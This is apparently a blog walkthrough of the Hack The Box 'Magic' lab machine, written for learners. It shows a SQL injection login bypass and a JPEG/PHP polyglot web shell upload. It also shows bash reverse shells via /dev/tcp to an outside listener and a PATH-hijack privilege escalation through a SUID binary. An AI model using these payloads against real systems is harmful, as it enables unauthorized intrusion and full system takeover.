---
title: "Hackthebox Magic Walkthrough"
description: "Hackthebox Magic Walkthrough"
date: 2026-12-10 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Magic,Walkthrough,Linux]
image :
    path : /assets/img/magic/banner.png
---

- Magic is a Linux Medium Level Machine . it hosts a photo portfolio with a login that is vulnerable to sql injection , and an upload page that only checks the magic bytes of the file . i bypass the image check with a polyglot php file to get a shell as www-data , pull the mysql credentials from the app config and dump the database to move to theseus . finally a custom suid binary calls system commands without an absolute path , so i hijack the PATH to run my own binary as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/magic]
└─$ nmap -sC -sV -p- 10.129.2.118 --min-rate=5000 -oN magic.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Magic Portfolio
```

![](/assets/img/magic/20260107123759.png)

![](/assets/img/magic/20260107123829.png)

- i ran feroxbuster and found an uploads folder along with a login page .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/magic]
└─$ feroxbuster --url http://10.129.2.118/ -w /usr/share/dirb/wordlists/common.txt
http://10.129.2.118/images/uploads/
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the login was vulnerable to sql injection . i ran sqlmap against the captured request and dumped the admin credentials .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/magic]
└─$ sqlmap -r req.txt --level 5 --risk 3
Database: Magic
Table: login
[1 entry]
+----+----------------+----------+
| id | password       | username |
+----+----------------+----------+
| 1  | Th3s3usW4sK1ng | admin    |
+----+----------------+----------+
```

- a simple `admin' -- -` works as well . once logged in there was an upload feature that only checked the image magic bytes , so i built a polyglot : a jpeg header followed by a php command executor and named it `something.php.jpg` .

![](/assets/img/magic/20260107125048.png)

![](/assets/img/magic/20260107125212.png)

![](/assets/img/magic/20260107125308.png)

![](/assets/img/magic/20260107125636.png)

![](/assets/img/magic/20260107125726.png)

```
Content-Disposition: form-data; name="image"; filename="something.php.jpg"
Content-Type: image/jpeg

ÿØÿá=Exif
<?php
if (isset($_GET['cmd'])) {
system($_GET['cmd'] . ' 2>&1');
}
?>
```

![](/assets/img/magic/20260107134711.png)

- browsing to the uploaded file with a cmd parameter gave me command execution , which i turned into a reverse shell .

```
/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.61/8888 0>&1'
```

![](/assets/img/magic/20260107135254.png)

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/magic]
└─$ penelope -p 8888
[+] Got reverse shell from magic~10.129.2.118-Linux-x86_64 😍️ Assigned SessionID <1>
www-data@magic:/var/www/Magic/images/uploads$
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the app config held the mysql credentials for the theseus user .

```
www-data@magic:/var/www/Magic$ cat db.php5
    private static $dbUsername = 'theseus';
    private static $dbUserPassword = 'iamkingtheseus';
```

- su did not work directly , so i dumped the database using mysqldump with those creds to confirm the data and then reused the earlier admin password to land as theseus .

```
www-data@magic:/tmp$ mysqldump -h localhost -u theseus -piamkingtheseus Magic
INSERT INTO `login` VALUES (1,'admin','Th3s3usW4sK1ng');
```

```
theseus@magic:~$ cat user.txt
```

- enumerating suid binaries i found a custom one , `/bin/sysinfo` , owned by root .

```
theseus@magic:~$ find / -type f -perm -u=s 2>/dev/null
/bin/sysinfo
```

- running strings on it showed that it calls `lshw` , `fdisk` and other commands without their absolute path .

```
theseus@magic:~$ strings /bin/sysinfo
lshw -short
fdisk -l
cat /proc/cpuinfo
```

- so i created a malicious `lshw` in my home that spawns a reverse shell , prepended my directory to the PATH and ran sysinfo . it ran my lshw as root .

```
theseus@magic:~$ echo '#!/bin/bash' > lshw
theseus@magic:~$ echo 'bash -i >& /dev/tcp/10.10.14.61/1223 0>&1' >> lshw
theseus@magic:~$ PATH=.:$PATH
theseus@magic:~$ chmod +x lshw
theseus@magic:~$ sysinfo
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/magic]
└─$ penelope -p 1223
[+] Got reverse shell from magic~10.129.2.118-Linux-x86_64 😍️ Assigned SessionID <1>
root@magic:~# cat /root/root.txt
```

![](/assets/img/magic/20260107142103.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
